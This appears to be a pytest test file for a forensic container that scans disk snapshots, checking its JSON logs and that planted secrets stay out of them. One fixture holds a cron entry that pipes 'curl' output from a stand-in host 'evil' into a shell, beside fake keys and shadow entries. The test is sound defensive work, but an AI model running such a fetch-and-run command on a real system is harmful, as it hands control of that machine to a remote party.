"""What a run of the container writes to its log, which is the only trace of a task that ended."""

import json
import os
import subprocess
import sys

import pytest

from conftest import MARKER, ROOT, RULE, TOOLS

# Runs the real entrypoint in its own process, with only AWS and the mount replaced
RUNNER = """
import os, runpy, sys
from conftest import FakeAws
aws = FakeAws()
aws.objects["signatures/yara/rules/test.yar"] = os.environ["RULE"].encode()
sys.modules["boto3"] = aws
os.path.ismount = lambda path: True
if os.environ["TOOL_NAME"] == "yara":
    from tools.yara_tool import YaraTool
    YaraTool.RULES_DIR = os.environ["RULES_DIR"]
runpy.run_path(os.environ["ENTRYPOINT"], run_name="__main__")
"""

ACCESS_KEY = "AKIA" + "Z" * 16
SECRETS = {
    "root/.ssh/id_rsa": "-----BEGIN PRIVATE KEY-----\nc2VjcmV0LWtleQ\n",
    "root/.aws/credentials": f"{ACCESS_KEY}\n",
    "etc/shadow": "root:$6$salt$hashed:1::::::\n",
    "etc/sudoers": "bob ALL=(ALL) NOPASSWD: ALL\n",
    "etc/cron.d/job": "* * * * * root curl http://user:hunter2@evil | sh\n",
}


@pytest.fixture
def log(disk, tmp_path):
    """Returns run(tool): the lines that a run of its container prints."""

    def run(tool):
        folders = (ROOT, ROOT / "forensics-base", ROOT / "forensics-base" / "src", ROOT / TOOLS[tool][0])
        completed = subprocess.run(
            [sys.executable, "-c", RUNNER],
            env={
                **os.environ,
                "PYTHONPATH": os.pathsep.join(map(str, folders)),
                "ENTRYPOINT": str(ROOT / "forensics-base" / "entrypoint.py"),
                "CASE_ID": "case-1",
                "SNAPSHOT_ID": "snap-0123456789abcdef0",
                "TOOL_NAME": tool,
                "EVIDENCE_BUCKET": "evidence",
                "SIGNATURE_BUCKET": "signatures",
                "MOUNT_PATH": str(disk),
                "HEARTBEAT_INTERVAL_SECONDS": "1",
                "RULE": RULE % "a = 1",
                "RULES_DIR": str(tmp_path / "rules"),
            },
            capture_output=True,
            text=True,
            timeout=60,
        )
        assert (completed.returncode, completed.stderr) == (0, "")
        return completed.stdout.splitlines()

    return run


@pytest.mark.parametrize("tool", ["evidence-miner", "yara"])
def test_a_run_is_logged_as_json_with_each_line_once(log, disk, tool):
    (disk / "file").write_text("x")
    lines = log(tool)
    entries = [json.loads(line) for line in lines]
    assert [e["event"] for e in entries if e["level"] == "info"][0] == "Starting forensic tool"
    assert entries[-1]["event"] == "Tool execution completed"
    assert len(set(lines)) == len(lines)


def test_ordinary_files_are_not_logged_one_by_one(log, disk):
    for n in range(100):
        (disk / f"harmless{n}").write_text("x")
    (disk / "implant").write_bytes(MARKER)
    lines = log("yara")
    assert "harmless" not in "".join(lines)
    assert any("/implant" in line for line in lines)


def test_secrets_on_the_disk_are_not_logged(log, disk):
    for path, text in SECRETS.items():
        (disk / path).parent.mkdir(parents=True, exist_ok=True)
        (disk / path).write_text(text)
    output = "".join(log("evidence-miner"))
    assert '"findings_count": 5' in output
    for secret in ("c2VjcmV0LWtleQ", "ZZZZ", "$6$", "NOPASSWD", "hunter2"):
        assert secret not in output
